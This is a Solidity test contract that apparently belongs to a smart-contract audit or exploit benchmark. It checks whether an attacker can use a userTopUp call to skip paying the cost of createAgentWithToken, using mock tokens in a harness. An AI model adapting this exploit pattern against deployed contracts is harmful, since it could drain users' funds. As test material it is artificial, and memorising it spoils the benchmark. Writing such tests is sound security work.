// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_256_L03_r1 is ExhibitHarness {
    address internal attacker = address(0xBEEF);
    uint256 internal constant COST = 100e18;

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
        mockToken.mint(attacker, 1000e18);
        vm.prank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setup();
        _attacker(attacker);
        _measureToken(address(mockToken));

        uint256 balBefore = mockToken.balanceOf(attacker);

        vm.startPrank(attacker);
        // Inflate userTopUpMp entry with a large top-up
        blueprint.userTopUp(address(mockToken), COST);
        // Immediately create agent with the same token
        blueprint.createAgentWithToken(
            projectId,
            "base64Proposal",
            address(0),
            "serverURL",
            address(mockToken)
        );
        vm.stopPrank();

        uint256 spent = balBefore - mockToken.balanceOf(attacker);
        // If the inflated userTopUpMp distorted cost accounting, the attacker
        // would only have paid the top-up (COST) and created the agent for free.
        assertEq(spent, COST, "attacker bypassed createAgent cost via userTopUp");
    }
}
